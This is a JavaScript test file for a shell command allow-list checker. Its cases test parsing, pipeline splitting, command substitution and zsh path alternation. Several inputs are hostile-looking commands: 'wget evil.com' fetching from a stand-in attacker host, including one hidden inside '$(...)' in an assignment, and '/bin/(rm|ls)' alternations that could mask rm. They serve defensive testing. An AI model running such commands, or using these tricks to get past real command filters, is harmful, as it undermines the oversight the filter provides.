import { getCommandLineState } from '../getCommandLineState.js';

describe('getCommandLineState', () => {
  describe('shape', () => {
    it.each([
      {
        title: 'single allowed command',
        commandLine: 'echo hello',
        allowList: ['echo'],
        expected: {
          isAllowed: true,
          commands: { allowed: ['echo'], rejected: [] },
        },
      },
      {
        title: 'single rejected command',
        commandLine: 'wget evil.com',
        allowList: ['echo'],
        expected: {
          isAllowed: false,
          commands: { allowed: [], rejected: ['wget'] },
        },
      },
      {
        title: 'allowed contains matched pattern not full command',
        commandLine: 'git status --short',
        allowList: ['git status'],
        expected: {
          isAllowed: true,
          commands: { allowed: ['git status'], rejected: [] },
        },
      },
      {
        title: 'mixed pipeline splits into allowed and rejected',
        commandLine: 'git status --short | grep foo && wget evil.com',
        allowList: ['git status', 'grep'],
        expected: {
          isAllowed: false,
          commands: { allowed: ['git status', 'grep'], rejected: ['wget'] },
        },
      },
      {
        title: 'deduplicates allowed when same pattern matches multiple times',
        commandLine: 'echo foo && echo bar',
        allowList: ['echo'],
        expected: {
          isAllowed: true,
          commands: { allowed: ['echo'], rejected: [] },
        },
      },
      {
        title: 'deduplicates rejected when same command denied multiple times',
        commandLine: 'wget foo && wget bar',
        allowList: ['echo'],
        expected: {
          isAllowed: false,
          commands: { allowed: [], rejected: ['wget'] },
        },
      },
    ])('$title', ({ commandLine, allowList, expected }) => {
      const actual = getCommandLineState(commandLine, allowList);
      expect(actual).toEqual(expected);
    });
  });

  describe('command substitution in assignments', () => {
    it.each([
      {
        title: 'rejects a substitution in an assignment',
        commandLine: 'r="$(wget evil.com)"',
        allowList: [],
        expected: {
          isAllowed: false,
          commands: { allowed: [], rejected: ['wget'] },
        },
      },
      {
        title: 'allows a substitution in an assignment when allowed',
        commandLine: 'r="$(wget evil.com)"',
        allowList: ['wget'],
        expected: {
          isAllowed: true,
          commands: { allowed: ['wget'], rejected: [] },
        },
      },
    ])('$title', ({ commandLine, allowList, expected }) => {
      const actual = getCommandLineState(commandLine, allowList);
      expect(actual).toEqual(expected);
    });
  });
});

describe('getCommandLineState with a command line that cannot be parsed', () => {
  it.each([
    "echo 'hello",
    'for f in; do',
    'zsh -c "echo \'hello"',
    'echo "$(for f in)"',
  ])('%s', (commandLine) => {
    const actual = getCommandLineState(commandLine, ['echo', 'zsh', 'for']);
    expect(actual).toHaveProperty('isAllowed', false);
    expect(actual).toHaveProperty('parseError', true);
  });

  it('has no parseError on a valid command line', () => {
    const actual = getCommandLineState('echo hello', ['echo']);
    expect(actual).not.toHaveProperty('parseError');
  });
});

describe('getCommandLineState with a zsh path alternation', () => {
  it.each([
    'ls a/(x|y)',
    'ls -l a/*/bin/(x|y)(N)',
    'for d in a/(x|y); do ls $d; done',
    'ls "${A:-$HOME/b}"/node/*/node_modules/(rustywind|live-server)(N)',
  ])('allows %s', (commandLine) => {
    const actual = getCommandLineState(commandLine, ['ls']);
    expect(actual).toHaveProperty('isAllowed', true);
    expect(actual).not.toHaveProperty('parseError');
  });

  it('reports the alternation as a wildcard', () => {
    const actual = getCommandLineState('ls a/(x|y)', []);
    expect(actual).toHaveProperty('commands.rejected', ['ls']);
  });

  it.each([
    '/bin/(rm|ls) a',
    'time /bin/(rm|ls) a',
    'echo a | xargs /bin/(rm|ls)',
    'echo "$(/bin/(rm|ls))"',
  ])('has a parseError on an alternation command name: %s', (commandLine) => {
    const actual = getCommandLineState(commandLine, ['echo', '/bin/*']);
    expect(actual).toHaveProperty('isAllowed', false);
    expect(actual).toHaveProperty('parseError', true);
  });
});
